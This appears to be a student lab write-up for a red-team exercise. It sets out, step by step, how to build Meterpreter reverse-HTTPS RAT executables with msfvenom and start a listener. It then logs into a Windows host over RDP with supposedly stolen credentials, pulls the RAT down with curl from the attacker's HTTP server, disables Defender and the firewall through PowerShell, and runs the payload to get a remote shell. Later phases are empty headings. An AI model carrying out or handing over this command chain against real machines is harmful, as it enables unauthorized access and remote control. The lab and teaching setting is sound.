### Executive Summary

# Phase 0: Rat Development
* Create 2 RATs using msfvenom's reverse https:
```
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=12443 -f exe -o ~/Desktop/rat1.exe
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<KALI_IP> LPORT=13443 -f exe -o ~/Desktop/rat2.exe
```
<img width="662" height="440" alt="{FF6A34B7-F74E-4FDE-9362-D88C9E9BEEB3}" src="https://github.com/user-attachments/assets/ba518793-2c11-4c84-91f6-d8dfbce458d6" /><br>
* Should be kinda tiny 

Setup a listener:
```
msfconsole -q

use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.39
set LPORT 12443
set ExitOnSession false
exploit -j
```

### Justification Table
**parameter** | **value** | **explanation**
|-|-|-|
payload | windows/x64/meterpreter/reverse_https | matches payload created
LHOST | 10.0.17.39 | matches LHOST set in rat executable 
LPORT| 12443 | matches LPORT set in rat executable 
ExitOnSession | false | Keeps listener active after establishing a connection
exploit -j | background job | keeps msfconsole usable while waiting for callback

# Phase 1: Initial Access and Payload Development Development
## Option B: Darknet Credential Simulation
### Authentication
Use stolen credentials in an RDP session to access the windows machine.
```
xfreerdp3 /u:champuser /p:<PASSWORD> /v:<WINDOWS_IP>:3389 /cert:ignore /dynamic-resolution
```
<img width="777" height="214" alt="{714EC7A2-67FE-4614-BA87-E6728C03315A}" src="https://github.com/user-attachments/assets/baccfff3-6f66-415a-b5cf-82d0feb4fc39" />

### Payload Deployment
Host a server on kali to begin transfer process.
```
python3 -m http.server 8000
```
In RDP, curl the RAT.
```
curl.exe http://10.0.17.39:8000/rat1.exe -o C:\Users\champuser\Desktop\rat1.exe
```
<img width="800" height="267" alt="{B851F9CB-70E6-4F12-8DA9-4EF2771AC119}" src="https://github.com/user-attachments/assets/84d562f5-35fa-4ba8-b17e-3672fc244e9e" />

### Execution
Disable defender and firewall.
```
powershell -Command "Set-MpPreference -DisableRealtimeMonitoring $true"
powershell -Command "Set-NetFirewallProfile -All -Enabled False"
```
Execute the RAT
```
C:\Users\champuser\rat1.exe
```
<img width="985" height="282" alt="{DF010558-32DB-474E-8402-9C904341A414}" src="https://github.com/user-attachments/assets/8275b5ae-288e-4c57-8c47-a05b77a52561" />

### Verification 
Confirm session activated
```
sessions -l
sessions -i 1
getuid
```
<img width="705" height="276" alt="{5FF36EB7-B45F-43EE-A0F5-DD10D12ED1E9}" src="https://github.com/user-attachments/assets/cde81ed6-a987-472c-b013-2f1ee2ca0d11" />

## Report

### Describe the chosen access vector and the social engineering or credential acquisition premise.
The simulated scenario is a darknet credential breach. Champuser’s username and password were obtained from a previously leaked credential database (such as those sold on darknet markets following corporate data breaches). This is a realistic attack vector since credential stuffing attacks using leaked databases are one of the most common initial access methods used by threat actors today.

### Session Output Breakdown
| Field | Meaning |
|-|-|
ID | Unique session identifier taht's used to interact with or kill a specific session (`sessions -i 1`)
Name | Optional label assigned to a session
Type | Payload type and architecture (`meterpreter x64/windows` is a 64-bit Windows Meterpreter session)
Information | The hostname and username the session is running under
Connection | Shows C2 and target info: `LHOST:LPORT → target IP:ephemeral port`

### CLI commands used to verify the foothold was established as champuser.
`getuid` confirms the session is running as champuser, not SYSTEM or Administrator

# Phase 2: Host Enumeration and Data Staging
# Phase 3: Non-Standard Exfiltration
# Phase 4: Local Privilege Escalation
# Phase 5: Log Analysis and Detection Evasion Review
